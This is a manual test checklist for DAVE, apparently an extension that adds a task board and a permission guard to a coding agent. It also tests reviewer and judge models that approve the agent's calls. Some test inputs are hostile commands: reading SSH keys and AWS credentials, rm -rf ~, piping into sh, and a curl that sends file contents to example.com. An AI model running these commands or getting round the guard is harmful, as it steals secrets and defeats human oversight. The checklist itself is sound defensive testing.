# Hand acceptance checklist

Roadmap item #4. The README and `docs/dave-implementation.md` say several features
are untested. This list is the smallest set of things to try by hand, so later work
isn't built on features that don't work. No new automated tests are proposed.

**How to use it:** run `pi` in this folder (trust the folder), go through the sections you
care about, and tick or annotate each item. Tell DAVE which ones failed and what you
saw; that decides what gets fixed before roadmap #1 to #3.

Scratch rule: do the worker tests (sections F and G) in a throwaway git repo, not here.

---

## A. Baseline (no model needed)

| # | Do | Look for | Result |
|---|---|---|---|
| A1 | `node --test tests/*.test.mjs` | 90 pass, 0 fail (it was 90/90 on 2026-11-14) | ☐ |
| A2 | `DAVE_PI_PACKAGE=~/.pi/agent/install/releases/1.5.2/node_modules/@earendil-works/pi-coding-agent node scripts/verify-dave.mjs` | No "Pi runtime loading skipped" line; both extensions load in the real pi | ☐ |

## B. Task board (`/dave`)

| # | Do | Look for | Result |
|---|---|---|---|
| B1 | `/dave start Try the board`, then `/dave plan one step`, `/dave decision use X` | Each prints the board JSON; one active task only | [x] |
| B2 | `/dave done` right away | Refused: "record fresh evidence before completion" | [x] |
| B3 | `/dave evidence ran checks, all green`, then `/dave done` | Done; board empty, queue kept | [x] |
| B4 | Start a task, `/dave evidence x`, quit pi, resume the same session (`pi -c`) | "DAVE resumed: …" notice; `/dave done` blocked until you add new evidence | ☐ |
| B5 | Start a task, quit, open a **new** session, `/dave status` | Board comes back with a "DAVE resumed from .dave/task.json" notice (roadmap #1). Before 2026-11-14 this was an empty board | ☐ |
| B6 | Ask DAVE in chat to "start a task to rename X" and watch | It uses the `dave_task` tool without an approval card (rule is `allow`) | ☐ |

## C. Guard basics

| # | Do | Look for | Result |
|---|---|---|---|
| C1 | `/guard` | Rules listed with line numbers | ☐ |
| C2 | `/guard test git push` | `ask` with the matching rule | ☐ |
| C3 | `/guard test rm -rf ~` | Last-look stop (you'd have to type `RUN`) | ☐ |
| C4 | `/guard test-file .env` and `/guard test-read ~/.ssh/id_rsa` | Blocked as built-in protection | ☐ |
| C5 | Ask DAVE to "run `git push`" | Approval card; press **Esc** and confirm the call is blocked | ☐ |
| C6 | `/guard test cat $HOME/.aws/credentials` | **Should block.** If it says allow, audit finding A is still open | ☐ |
| C7 | `/guard test echo 'git push' \|& sh` | **Should block.** If allow, audit finding B is still open | ☐ |

C6 and C7 are read-only checks against the real rules; nothing runs.

## D. Pattern approvals (untested per README)

| # | Do | Look for | Result |
|---|---|---|---|
| D1 | Ask DAVE to `cat docs/dave-roadmap.md` while a rule would ask (e.g. `/guard dial ask-before-everything` first) | Card offers **Allow a pattern…**; suggestions like `cat docs/*.md` | ☐ |
| D2 | Choose **This session**, edit the pattern, confirm the preview | The next matching `cat docs/*.md` runs without a card; `cat src/x` still asks | ☐ |
| D3 | `/guard clear-patterns` | The pattern no longer applies | ☐ |
| D4 | Restore: `/guard dial ask-before-anything-leaves` | Back to the default | ☐ |

## E. Dials (optional; only if you use them)

| # | Do | Look for | Result |
|---|---|---|---|
| E1 | `/guard dial` | The five settings listed, current one marked | ☐ |
| E2 | `/guard dial trust-the-model` and ask for a harmless command no rule covers | A one-line note saying the model allowed it; `/guard dial ask-before-anything-leaves` afterwards | ☐ |

## F. Reviewer (`dave_review`)

| # | Do | Look for | Result |
|---|---|---|---|
| F1 | Ask DAVE: "use dave_review to check `.pi/lib/board.ts` for bugs" | Approval card first; then review text comes back | ☐ |
| F2 | Ask the reviewer (via the task text) to "also create a file tmp.txt" | No file created; it reports it cannot write | ☐ |
| F3 | Decline the card | Nothing runs; DAVE says it was declined | ☐ |

## G. Writer (`dave_implement`), in a scratch repo

| # | Do | Look for | Result |
|---|---|---|---|
| G1 | In a scratch repo with one commit, ask DAVE to use `dave_implement` to add a small file | Approval card; then a reply naming `.dave/worktrees/<id>` and branch `dave/worker-<id>` | ☐ |
| G2 | `git -C <worktree> status` and `git diff` | Only the intended file(s); no changes to `.git`, `.pi`, `AGENTS.md` | ☐ |
| G3 | Note whether the worktree held a copied `.pi/guard.jsonc` | Per docs, exclude it from integration if the repo had none | ☐ |
| G4 | Quit and reopen pi, look at the session | Worker record shows as interrupted or finished, not "running" | ☐ |

Clean up the scratch worktree yourself (`git worktree remove …`); DAVE never deletes it.

## H. Publisher (`dave_publish_update`), decline path only

| # | Do | Look for | Result |
|---|---|---|---|
| H1 | Run `/dave-update` and let DAVE reach the publish step; **decline** the card | No PR, no network call, clear message | ☐ |

Skip the approve path unless you have a scratch GitHub repo and token set up for it.

## I. Integrations (only if configured)

| # | Do | Look for | Result |
|---|---|---|---|
| I1 | `/mcp` | `fetch` connected; Redmine/GitHub listed if set up | ☐ |
| I2 | Ask DAVE to fetch a public page | Result returned; no card for a read | ☐ |
| I3 | With `DAVE_REDMINE_API_KEY` set, ask for a Redmine issue by number | Issue shown; asking it to comment or update fails (no such tool) | ☐ |

## J. Task board persistence, checks and gates (roadmap #1 to #3; new, never run in live pi)

These are the live-pi checks the automated tests cannot give: the tests drive DAVE through a mock of pi's
API. Do them in `docs/example-project` (`cd docs/example-project`, run `pi`, trust the folder). Put it back
afterwards with `git restore pocket_ledger tests` and delete `.dave/task.json` (or `/dave drop`).

| # | Do | Look for | Result |
|---|---|---|---|
| J1 | `/dave start Try the board`, quit pi, run `pi` again in the same folder | "DAVE resumed from .dave/task.json: Try the board…" at startup; `.dave/task.json` exists and git does not list it | ☐ |
| J2 | `/dave done` | Refused: "the session was resumed, so record fresh evidence first" | ☐ |
| J3 | `/dave check` | Two results: unit tests PASS, sample file FAIL (the seeded bug); `/dave status` shows two `[ran tree …]` evidence lines and `"checksFailing": true` | ☐ |
| J4 | `/dave done` | Refused: "the last check failed" | ☐ |
| J5 | Ask DAVE: `/fix-bug parse_amount rejects "$1,200.50" so data/sample.csv fails` | It starts a task, runs `dave_check` (not a typed claim) to reproduce, writes one test, fixes, runs `dave_check` again, and does **not** call `done` itself | ☐ |
| J6 | After it reports, edit any line of `pocket_ledger/parse.py` yourself, then `/dave done` | Refused: "files changed after the last evidence". `/dave check`, then `/dave done` works (write the handoff first) | ☐ |
| J7 | Redo a fix; after a green `/dave check`, ask DAVE to `git commit` and approve it, then `/dave done` | Accepted: committing the same files does not make evidence stale. **This makes a real commit**: run it on a scratch branch (`git switch -c scratch-j7`) and delete the branch afterwards | ☐ |
| J8 | In a task with failing checks, type `/dave done force` | Accepted. Also ask DAVE to "mark the task done even though the check failed": it should not be able to bypass. `/dave drop` on an active task first asks (Cancel / Pause / Archive / Drop, showing what it holds); only Drop clears it, and the queue stays. `/dave pause` and `/dave archive` keep the task whole; `/dave resume <id>` brings either back | ☐ |
| J9 | `/dave queue !high Fix X`, `/dave queue Later`, `/dave priority <id> backlog`, `/dave next` | `next` starts the high item; a `backlog` item is skipped until you type `/dave next <id>`; an unknown level (`!urgent`) is refused naming the allowed ones | ☐ |
| J10 | Start a task, run the checks (`/dave check`), `/dave done` | The task stays active as **REVIEW** (Ready for sign-off); `/dave signoff` finishes it. With `"signoff": false` under `board` in `.dave/config.json`, `done` finishes at once | ☐ |
| J11 | `/dave block waiting for the API key`, then `/dave unblock` | The card shows **BLOCKED** with the reason, then clears; the model's board note says the task waits for you | ☐ |
| J12 | Set `"priorities": ["p0","p1","p2"]` in `.dave/config.json`, `/dave config`, `/dave queue !p0 x` | Config shows your levels; old tasks with a removed level keep it and sort last | ☐ |
| J13 | Finish, drop and archive a task, then `cat .dave/events.jsonl` | One `finished` line each for done (`outcome: done`) and drop (`dropped`); archive is an `archived` line, not a finish | ☐ |
| J14 | In a git worktree of the repo, start pi and run `/dave` | It shows the main checkout's board (one board per repo) | ☐ |
| J9 | Ask DAVE to "add a line `x = (` to `pocket_ledger/parse.py`" | After the edit, the tool result shows `[DAVE after-edit check failed]` with a SyntaxError, and DAVE reacts to it | ☐ |
| J10 | With an active task, ask DAVE to "add a comment to `report.py` and stop" | When it stops, a "DAVE stop gate" message appears and DAVE takes one more turn to run `dave_check`. It does not repeat for the same prompt | ☐ |
| J11 | Ask DAVE to edit `.pi/checks.json` | The red card asks you to type `RUN`; with no one to answer, it is blocked | ☐ |
| J12 | In `agent-dave` itself, `/dave start x` then `/dave check` | One check, `node --test tests/*.test.mjs`, PASS with 90 tests; evidence labelled `ran` | ☐ |

If J9 or J10 do nothing at all, the likely cause is that pi does not deliver `tool_result` or `agent_before_settle` the
way `docs/extensions.md` describes, or does not accept `continue: true`. Tell DAVE which, with any error shown.

## K. Installed skills: read and run freely, change only with RUN (new; never run in live pi)

Prompted by the D.A.V.E. orchestrator skill hitting a RUN card just to run its own script. Run these in `agent-dave`.
The skill lives at `~/.pi/agent/skills/dave` (a link to `~/.agents/skills/dave`).

| # | Do | Look for | Result |
|---|---|---|---|
| K1 | `/skill:dave` and ask "what should I work on?" | The skill loads and runs `scripts/dave.sh …` with **no** red RUN card and no approval card for reading the skill's files or running its script | ☐ |
| K2 | `/guard test /home/YOU/.pi/agent/skills/dave/scripts/dave.sh config` and `/guard test cat /home/YOU/.pi/agent/skills/dave/SKILL.md` | Both `allow`, with `installedSkills` as the reason | ☐ |
| K3 | Ask DAVE to change a line in `~/.pi/agent/skills/dave/SKILL.md` (do not approve) | The red RUN card appears; declining blocks it | ☐ |
| K4 | `/guard test rm /home/YOU/.agents/skills/dave/SKILL.md` | Needs RUN (same card), through the `~/.agents/skills` spelling too | ☐ |
| K5 | Set `"installedSkills": "ask"` in `.pi/guard.jsonc`, then K2 again | Now asks; set it back to `"allow"` afterwards | ☐ |
| K6 | Ask DAVE to run a script from a skill folder inside a project (`.pi/skills/…/scripts/x.sh`) | Still asks (project skills are not on the open list) | ☐ |

Known edges, not bugs: `bash -c '…dave.sh'` and `sed -n … SKILL.md` are decided as ordinary commands, so the second may still ask. Use the `read` tool or `cat`/`head` for skill files. If the red card still shows up for a plain `dave.sh` call, tell DAVE the exact command.

## L. From the first live session: fewer prompts, a calmer stop gate, a clearer board (roadmap #18 to #22; never run in live pi)

The numbers to beat come from `pi-session-2026-11-14T19-38-35`: 238 s for one prompt, 132 s of it waiting on approvals, first call
13,204 tokens in 36.7 s. Run these in `agent-dave`.

| # | Do | Look for | Result |
|---|---|---|---|
| L1 | Ask "What's the git status and what were the last 5 commits?" | The answer arrives with **no** approval cards | ☐ |
| L2 | `/guard test git status`, then `/guard test git diff --output=x`, `/guard test git commit -m x`, `/guard test cat /etc/hostname` | The first is `allow` (reason: read-only commands); the other three ask | ☐ |
| L3 | Set `"readOnlyCommands": "ask"`, then L2's first line again | It asks; set it back to `"allow"` | ☐ |
| L4 | Resume a session that still has an old task (or `/dave start x`, quit, `pi`), then ask "What should we work on?" | **No** "DAVE stop gate" message: nothing was changed in this prompt | ☐ |
| L5 | In a task, ask DAVE to add a comment to a file and stop | The stop gate speaks once; DAVE runs `dave_check` and replies in about one line | ☐ |
| L6 | In a resumed session ask "What should we work on?" | It describes the old task's evidence as **stale** (re-run `dave_check`), says how long ago it was saved ("today", "3 days ago"), and does not call it a pending review | ☐ |
| L7 | After L6, let it run `dave_check` | Its next message says the evidence is now fresh (the result ends with "Board now: …") | ☐ |
| L8 | `/dave check` in `agent-dave` | Evidence reads `ℹ tests N; ℹ pass N; ℹ fail 0`, not `ℹ duration_ms …` | ☐ |
| L9 | `/export` a new one-prompt session and compare the first call's input tokens | About 10k, down from 13,204 (the 14 AWS skills are no longer listed); the first call is quicker | ☐ |
| L10 | Add `{ "skills": ["../skill-packs/aws"] }` to `.pi/settings.json` (type RUN), `/reload` | The AWS skills are listed again; remove the line afterwards | ☐ |

### What the first L1-L10 session (`L1-L10.jsonl`) showed

Read from the session file, not ticked for you. "Not shown" means the session has no evidence either way (slash commands such as
`/guard test` are not recorded in it).

| # | Result | Evidence |
|---|---|---|
| L1 | Pass | `git status --short && git log --oneline -3` ran in the same second it was called. A later command waited 107 s because of `2>/dev/null` (fixed, roadmap #26) |
| L2, L3, L10 | Not shown | |
| L4 | Pass | "what should we work on?" got no stop-gate message |
| L5 | Pass | After a docs edit the gate spoke once; DAVE ran `dave_check` and answered in one line (11 s) |
| L6 | Partly | No "review pending" misreading, and it set the stale "testing" task aside. It did not say the evidence was stale or how old the task was, called `dave_task status` anyway, and did not load the `dave` skill (roadmap #28) |
| L7 | Pass | The `dave_check` result ended "Board now: Evidence is recorded and fresh"; the next message did not call it stale |
| L8 | Pass | Evidence line: `ℹ tests 90; ℹ pass 90; ℹ fail 0` |
| L9 | Pass | First call 10,409 tokens (was 13,204) in 27.0 s (was 36.7 s); 25 skills listed (was 39) |

New in this session: **every prompt start missed the prompt cache** (roadmap #25), and L11 below tests the fix once chosen.

| # | Do | Look for | Result |
|---|---|---|---|
| L11 | Run 3 prompts in a row in one session without recording evidence or changing the board in between, then `/export` | `cacheRead` above 0 on the first call of prompts 2 and 3. After a prompt that changes the board (a `dave_check`), the next prompt's first call also hits (only the few hundred tokens of the new board message are read) | ☐ |
| L12 | After the `AGENTS.md` change, ask "What should we work on?" in a resumed session | It does not call `dave_task status` first, and it loads the `dave` skill | ☐ |

## M. Reviewer model, judge and audit settings (per user; new, never run in live pi)

Needs two model addresses for M3 to M6 (for example your local server and a hosted one, or two local servers). Everything is saved
in `~/.pi/agent/guard-models.json` and logged to `~/.pi/agent/guard-audit.jsonl`; delete the first file to start over.

| # | Do | Look for | Result |
|---|---|---|---|
| M1 | `/guard models` | Shows `modelCheck: off`, `judge: check-rules-only`, `first: model`, `audit: on`, the model this session runs and how many model addresses are connected | ☐ |
| M2 | `/guard dial trust-the-model` | Applies, and says no reviewer model is set so those calls still ask you. With one address connected it also says why a reviewer would run on the same server | ☐ |
| M3 | `/guard models modelCheck <the model this session is using>` | **Refused**: "may not approve its own work". Nothing saved | ☐ |
| M4 | `/guard models modelCheck <a model on the same server>` | "not changed yet", a level-2 caution, and the exact command with `yes`. Repeat with `yes`: saved | ☐ |
| M5 | `/guard models modelCheck <a model on another address>`, then ask DAVE to `rm` a scratch file | The reviewer is asked (`activity` line names it); if it allows, one info line says so and no card appears | ☐ |
| M6 | `/guard models judge on` (judge connected), repeat M5 | Both are asked; a judge `ask` makes the whole call ask. With `first judge` the judge is asked first | ☐ |
| M7 | `/guard dial dave-take-the-wheel`, with the judge off (`/guard models judge off`) | Asks for `RUN` (not just `yes`) and lists why; the Turn the dial card asks you to type `RUN` | ☐ |
| M8 | `/guard audit 5` | One line per decision and per setting change you made above, command text short, no key or token in it | ☐ |
| M9 | Ask DAVE to edit `~/.pi/agent/guard-models.json` or `guard-audit.jsonl` | Red RUN card; with no one to answer, blocked | ☐ |
| M10 | Put `"explainer": "x/y"` and a `judge` `url` in a project `.pi/guard.jsonc` | `/guard` lists both as ignored; the judge does not change | ☐ |

## N. Install on a clean machine (user-level; new)

Run on a machine, or a fresh user account, that has never had DAVE. Needs `git` and `curl`. After the first line, `~/.pi/agent/dave` is DAVE's
home; everything else is in `~/.pi/agent`.

| # | Do | Look for | Result |
|---|---|---|---|
| N1 | `curl -fsSL https://raw.githubusercontent.com/thesawdawg/agent-dave/main/install.sh \| sh` | Lists what it will do and asks "Continue?"; then six green checks, a model prompt, and "Done". No sudo prompt | ☐ |
| N2 | Run N1 again | "Updating the copy…", "already in pi's package list", "Kept your safety policy", "Your AGENTS.md is already DAVE's"; nothing duplicated (`pi list` shows DAVE once) | ☐ |
| N3 | `mkdir ~/try && cd ~/try && pi`, then ask "Who are you, and which skills can you load?" | It names DAVE and lists `dave`, `coding-task`, `memory` (the skills come from the package, not from `~/.agents`) | ☐ |
| N4 | Ask it to create `hello.txt` containing `hi` | Allowed without a card (the default policy allows ordinary changes in the folder). `/guard` says rules come from `~/.pi/agent/guard.jsonc` | ☐ |
| N5 | Ask it to `git push` somewhere | A card asks first (the default policy) | ☐ |
| N6 | Ask "What should we work on?" | It loads the `dave` skill (K1/L12 now work on a clean machine) | ☐ |
| N7 | Put your own `~/.pi/agent/AGENTS.md` in first, then install | Yours is untouched and `AGENTS.dave.md` appears beside it | ☐ |
| N8 | In a project with its own `.pi/guard.jsonc`, `/guard` | Rules come from the project file only | ☐ |
| N9 | `~/.pi/agent/dave/setup.sh --update`, then `--uninstall`, then `pi list` | Update prints the version; uninstall removes DAVE from pi and lists what it left | ☐ |

## O. `/guard` and `/dave` as cards (new, never run in live pi)

Run these in pi's terminal UI, in a terminal about 100 columns wide, then once at 60 columns. Colour is a bonus: every badge also
spells its meaning in words (ALLOW, ASK, NEVER, RUN, ON, OFF, FRESH, STALE, FAILING, RAN, PASS, FAIL).

| # | Do | Look for | Result |
|---|---|---|---|
| O1 | `/guard` | A framed card in the chat with "Dial", "Your rules", "When no rule matches", "Always on", and "Models that look at calls". The ALLOW, ASK, and NEVER glyphs are green, amber, and red. Badge labels and details use the normal text color | ☐ |
| O2 | `/guard` in a narrow terminal (about 60 columns) | Nothing runs off the right edge; long rules wrap under their badge | ☐ |
| O3 | `/guard test git push origin main && rm -rf build`, then `/guard test cat ~/.ssh/id_rsa` | The call in its own box, one DECISION row, a "Step by step" list for the first; the second is a red NEVER card | ☐ |
| O4 | `/guard dial`, then `/guard dial dave-take-the-wheel` | The first marks the current dial with NOW; the second does not change anything and shows the risk rows and the exact `yes`/`RUN` command to repeat | ☐ |
| O5 | `/guard models`, `/guard audit 5`, `/guard judge` | Each is a card; models says OFF for a judge that is not connected, not ON | ☐ |
| O6 | `/guard off`, then `/guard on` | A red OFF card says what still protects you; ON confirms | ☐ |
| O7 | `/dave start Try the cards`, then `/dave` | A "task board" card: the task, an Evidence row (STALE until a check ran), plan/questions/decisions/queue only when there are any | ☐ |
| O8 | `/dave done` with no evidence | A red "done refused" card with the reason, not a raw error line | ☐ |
| O9 | `/dave check` (in the example project: one pass, one seeded failure) | A "checks run" card: a PASS row and a FAIL row with its output under it, then "Board now" | ☐ |
| O10 | Run `/guard` in a host without pi's terminal UI (VS Code's pi panel, if you use it) | The same content as plain text, readable, with `[ALLOW]`-style badges | ☐ |

## P. Versions, updates and saved model connection (new)

Needs a published release newer than the one you have installed, so run P2 onward after the maintainer pushes a release.

| # | Do | Look for | Result |
|---|---|---|---|
| P1 | Run the install again (or `~/.pi/agent/dave/setup.sh`) on a machine that already ran it | "Using your saved model connection: …"; no address or key is asked; your default model is unchanged | ☐ |
| P2 | `./setup.sh --reconfigure` | It asks for the address and key again | ☐ |
| P3 | `/dave version` when up to date | A card: "DAVE 0.x.y is the newest release", no network password prompt | ☐ |
| P4 | `/dave version` when a newer release exists | "update available", the new version, and a "What's new" list with the written summary first | ☐ |
| P5 | Turn the network off (or point `origin` at a private repo), then `/dave version` | A card that says it couldn't check and why (offline, or a login is needed), and stops. No hang over about 15 seconds | ☐ |
| P6 | `/dave upgrade`, choose "Not now" | Nothing changes. Then `/dave upgrade` again and accept | ☐ |
| P7 | After the upgrade, `/reload` (or restart pi), then `/dave version` | The new version; `/guard` and `/dave` still work; your model connection, policy and `AGENTS.md` are untouched | ☐ |
| P8 | Edit a file in `~/.pi/agent/dave`, then `/dave version` and `/dave upgrade` | Shows `-dirty`, says an upgrade would have to move off your changes, and does not upgrade | ☐ |
| P9 | In a clone: `git commit --allow-empty -m "updated stuff"` | Rejected with the format and examples; `git commit --allow-empty -m "chore: test"` is accepted | ☐ |
| P10 | With a policy older than the template: `/guard` | A "template upgrade is waiting" line; a session-start notice says the same once | ☐ |
| P11 | `/guard policy update`, pick **Cancel** | Nothing written: no backup file, `guard.jsonc` and `guard.base.jsonc` unchanged | ☐ |
| P12 | `/guard policy update` → **Accept all upgrades** → **Write it** | `guard.jsonc` gains the new rules (e.g. `git add` asks), `guard.jsonc.bak-<time>` beside it, `guard.base.jsonc` equals the template; your own rules sit in a "Your rules — kept by /guard policy update" block | ☐ |
| P13 | `/guard policy update` again | "Your policy is up to date with the template." | ☐ |
| P14 | `node scripts/policy-update.mjs --agent-dir ~/.pi/agent --repo <checkout> --check` | Prints "up to date" (or "N upgrades waiting" when the template moved again); the same command without `--check` on a terminal offers `[a] [r] [k] [s]` and a `write? [y/N]` that needs `y` | ☐ |
| P15 | On an ask card, **Bypass…** → `asks` → **This prompt**; then ask DAVE for another `git add` in the same prompt, then a new prompt | The current call runs; the second `git add` runs without a card; the next prompt asks again. Footer shows `bypass: asks · this prompt` while on | ☐ |
| P16 | `/guard bypass routine session`; type something other than `BYPASS`, then again and type `BYPASS` | Anything else cancels; `BYPASS` turns it on. A `git add` still asks (explicit ask rule not covered at `routine`); `/guard bypass off` ends it | ☐ |
| P17 | With `bypass: all` on, ask DAVE for a command a `never` rule covers and for `cat .env` | The never rule still blocks, `.env` stays blocked; neither was answered by the bypass | ☐ |
| P18 | With `bypass: asks` on, ask DAVE for something the floor covers, e.g. `curl "https://example.com/?d=$(cat README.md)"` (sends local data off this computer) | The floor still asks a person — `asks` does not cover it (`all` would) | ☐ |
| P19 | With `bypass: all session` on, switch model (`/model` or `model_select`) | A notice says the bypass ended because the model changed; the next ask-level call asks again | ☐ |
| P20 | With a bypass on, run `/guard` and `/guard test git add -A` | The overview shows the `bypass:` line; the test card reports the call would run under the bypass | ☐ |

## Q. Remote mode (removed 2026-11-21)

The pi-courier relay was removed from DAVE; remote control of agent sessions moves to manager-dave, which has its own hand checks. Nothing to test here.

## R. Model connections (new; roadmap #37; see [connections.md](connections.md))

Claude live-checked this on 2026-11-15 against the real servers, on a **copy** of your config: `check` listed both providers, `update` tagged them and repaired the default, a second run changed nothing, and pi loaded the result. Your real `~/.pi/agent` files were not touched.

| # | Do | Look for | Result |
|---|---|---|---|
| R1 | `node scripts/connections.mjs check` | Every provider listed, each model with a tag; `clef-flash…` shows `[decision-s1]`; a default that isn't in models.json is flagged | ☐ |
| R2 | `node scripts/connections.mjs update` before allowing | "has not been given permission"; nothing written | ☐ |
| R3 | `node scripts/connections.mjs allow`, then `update --dry-run` | A list of changes, then "(dry run: nothing written)"; files unchanged | ☐ |
| R4 | `update`, answer **n** to "Apply" | "Left everything as it was" | ☐ |
| R5 | `update`, answer **y** | Two backups printed (`models.json.dave-backup-…`, `settings.json.dave-backup-…`); names now tagged, ids unchanged; `defaultModel` is a chat model | ☐ |
| R6 | Run `update` again | "Nothing to change" | ☐ |
| R7 | Start `pi`, open `/model` | Names carry tags; the decision models are labelled, and the starting model is a chat model | ☐ |
| R8 | A model you named yourself, then `update` | Its name is kept; your `ollama` provider is only reported, unless you answered y to its question | ☐ |
| R9 | In pi: `/dave models check`, `/dave models update` | The same report; update asks with a confirm card and changes nothing if you decline | ☐ |
| R10 | `./setup.sh` on a fresh machine (or `DAVE_ALLOW_CONFIG_EDITS=yes`) | Step 7 asks the question; **No** is the default; with no terminal it asks nothing | ☐ |

## Live runs by Claude, not by you (2026-11-14)

Claude ran pi 1.5.2 itself with `pi --print --mode json` against your model server (`ollama` at `192.168.1.69:8080`, model
`qwen3.8-27b-iq3_s`), in a scratch clone of the repo with `DAVE_HOME` pointed at a scratch folder. With no one to answer, every "ask" is a
block, so "it ran" means "it needed no approval". It can **not** exercise approval cards, the red RUN card, or `/guard`; those stay yours (L2, L3,
L10, K3 to K6, and the J items about cards).

| Item | Result | What was seen |
|---|---|---|
| L1 | Pass | `git status && echo "---" && git log --oneline -5` ran with no approval; 21 s for the whole prompt |
| L4 | Pass | "What should we work on?" with an old task on the board: no stop-gate message |
| L5, J10 | Pass | After a real edit the model stopped, a `dave-stop-gate` message arrived, it ran `dave_check`, then answered in one line. pi honors `continue: true` from `agent_before_settle` |
| J9 | Pass | An edit that breaks the syntax came back with `[DAVE after-edit check failed]` and the `SyntaxError` appended; the model quoted it |
| L6 | Pass | It called the old evidence stale after the resume and did not call it a pending review. (The age it showed was "today"; that was a bug, fixed, see roadmap #29.) |
| L7 | Pass | `dave_check` ended "Board now: Evidence is recorded and fresh" and the model said so |
| L8 | Pass | Evidence reads `ℹ tests 90; ℹ pass 90; ℹ fail 0` |
| L9 | Pass | First call 10,032 tokens (smoke) to 10,627 (with the board), against 13,204 before |
| L11 | Pass, with limits | Same settings, unchanged board: 15,511 of 15,533 tokens cached (8 s). **Not cached:** the first call after a prompt that changed the board (16,798 tokens, 43.6 s), and any prompt after switching the thinking level |
| L12 | Pass | Loaded the `dave` skill first, cited the `AGENTS.md` rule, ran `dave.sh brief`, no `dave_task status` |
| K1 | Pass | Read `~/.pi/agent/skills/dave/SKILL.md` and ran `~/.pi/agent/skills/dave/scripts/dave.sh brief` with no card (exit 3 there only because the scratch `DAVE_HOME` is empty) |
| J1, J2 | Pass | A seeded `.dave/task.json` was the active task in a brand-new session, and evidence was reported stale |

**To repeat this yourself:** run `pi --print --mode json --offline --no-mcp --approve --provider ollama --model <id> --session-dir <dir> -- "<prompt>" < /dev/null`
inside a copy of the repo. `< /dev/null` matters: without it pi waits forever on standard input (a first run hung for 7 minutes). Add `--continue` to
carry on a session.

## Not covered on purpose

Hub dashboard (no compatible version pinned), the Android mode, and the judge model
(`/guard judge setup`). Add them later if you use them.

## Report back

Give DAVE the IDs that failed and anything surprising. Items C6 and C7 may fail by design today (they map to roadmap #15).

## S. Skills (roadmap #40, #41)

| # | Do this | Expect | Done |
|---|---|---|---|
| S1 | In pi, run `/dave skills` | Every installed skill with its size and listed/hidden; `Usage:` line | ☐ |
| S2 | In a terminal: `node scripts/skills.mjs check`, then `node scripts/skills.mjs install` and answer `y`, then `n` to the tidy question | The precheck lists what is where; missing recommended skills are cloned from GitHub and appear as real folders (not links) in `~/.agents/skills`; nothing else changes | ☐ |
| S5 | With a global `dave` skill present, start pi and `/export` | `dave` is listed once, from DAVE's `skills/dave`, not from `~/.agents/skills` | ☐ |
| S6 | Run `node scripts/skills.mjs install` again and answer `y` to the tidy question | Only extra copies go (a duplicate in `~/.pi/agent/skills`, a copy of `dave`); nothing is moved; hidden skills stay hidden | ☐ |
| S3 | `/dave skills hide web-pentest`, then `/reload` and send any prompt; `/export` the session | `web-pentest` is not in the skills list of the first request; `/skill:web-pentest` still loads it | ☐ |
| S4 | `/dave skills show web-pentest`, send a prompt | It is listed again | ☐ |

## U. Saving guard rules (roadmap #45)

| # | Do this | Expect | Done |
|---|---|---|---|
| U1 | In a folder with no `.pi/guard.jsonc` (your `~/.pi/agent/guard.jsonc` applies), get a command asked, choose **Allow a pattern…**, edit, then look at the "how long" card | Choices: This session, **Everywhere**, Back (no "This project"). Save it: no `ENOENT` warning; the message says it was saved in `~/.pi/agent/guard.jsonc`; the same command runs without asking next time | ☐ |
| U2 | In a folder that has its own `.pi/guard.jsonc`, the same flow | Choices: This session, This project, Everywhere, with a note that Everywhere does not apply in this folder | ☐ |
| U3 | **Always allow** in a folder with only your user policy | Saved in `~/.pi/agent/guard.jsonc` with no extra question; in a folder with both files, a "Save the rule where?" card | ☐ |
| U4 | `/guard dial …` and save, in a folder with only your user policy | Saved in `~/.pi/agent/guard.jsonc` (before, it quietly fell back to this session) | ☐ |

## X. Ladders and step-by-step review (roadmap #48)

| # | Do this | Expect | Done |
|---|---|---|---|
| X1 | Get `ls -la /home/<someone-else>/project/project-1/` asked, choose **Allow a pattern…** | Choices: the exact command, anything directly in `…/project`, anything under `/home/<someone-else>`; nothing as high as `/home` or `/`. The review card warns it is outside your folder | ☐ |
| X2 | Same with `cat docs/<a file>.md` inside a project | Exact, same file type in `docs`, anything directly in `docs`, anything under this folder (the project) | ☐ |
| X3 | Same with `rm docs/<a file>.md` | Exact (recommended), same type, anything directly in `docs`; no "everything under" rung | ☐ |
| X4 | Ask about `cd x && rm a.txt && mv a.txt b.txt` where `rm` and `mv` ask | A card per step that needs an answer ("Step 1 of 2…"), listing all steps with ✔ ▶ ◆ marks; the command runs only after both are approved | ☐ |
| X5 | In step 2 choose **Allow a pattern…** and save for this session, then run the same line again | Only the first step asks now, as an ordinary single question | ☐ |
| X6 | Leave `compoundCommands` unset (or set `"whole"`) and repeat | One question for the whole line; per-step answers live under More | ☐ |

## W. Cards that fit (roadmap #47)

| # | Do this | Expect | Done |
|---|---|---|---|
| W1 | Get a command with 40+ lines (a pasted script) asked, in a short terminal | The card fits the screen: a ▲/▼ line says how much is above or below, the choices and key hints stay at the bottom, PgUp/PgDn scroll the body | ☐ |
| W2 | In that card, find the highlighted line | The card opens with the highlighted (rule-triggering) line in view, not at the top | ☐ |
| W3 | Ask about a file with a very long path, in a narrow terminal (about 40 columns) | Every line wraps inside the frame; the path is complete when read across its lines; no right border is pushed off screen | ☐ |
| W4 | Resize the terminal while a card is open | The card re-flows to the new width and height | ☐ |

## V. Making patterns (roadmap #46)

| # | Do this | Expect | Done |
|---|---|---|---|
| V1 | Get `cat docs/<some file>.md` asked, choose **Allow a pattern…** | Plain choices (exact, same file type, any file here, any file below) with the pattern after each; the same-type one is marked Recommended | ☐ |
| V2 | Same with `rm <some file>` | The exact call is the recommended one; picking a wider one shows a heads-up on the review card | ☐ |
| V3 | Pick a wide choice | The review card says in words what it allows, shows the pattern, and lists how many real files it covers with examples. **Change the pattern** goes back to the choices | ☐ |
| V4 | Choose **Suggest one for me (AI)…** | A spinner, then the review card marked "suggested by … AI-written, can be wrong". A suggestion that doesn't fit the call is refused with a message and you are back at the choices | ☐ |
| V5 | **Type my own…**, enter a pattern that doesn't match | A plain message, then back to the choices (it no longer drops to the approval card) | ☐ |
| V6 | Save for this session, run another matching call | No question. Then save "everywhere" and try in a folder with no policy of its own | ☐ |
| V7 | Ask about a command with `&&` or a pipe, choose **Allow a pattern…** | A message saying a pattern can't cover it and pointing to Always allow | ☐ |

## T. Setup finish (roadmap #43)

| # | Do this | Expect | Done |
|---|---|---|---|
| T1 | `./setup.sh` on a clean machine, answer the questions | Steps 1 to 9 in order; no Redmine download unless you enabled Redmine | ☐ |
| T2 | At the end | Banner and a boxed report: pi, DAVE, guard, instructions, model, model upkeep, skills, GitHub, Redmine, helpers. `!` rows say what to fix | ☐ |
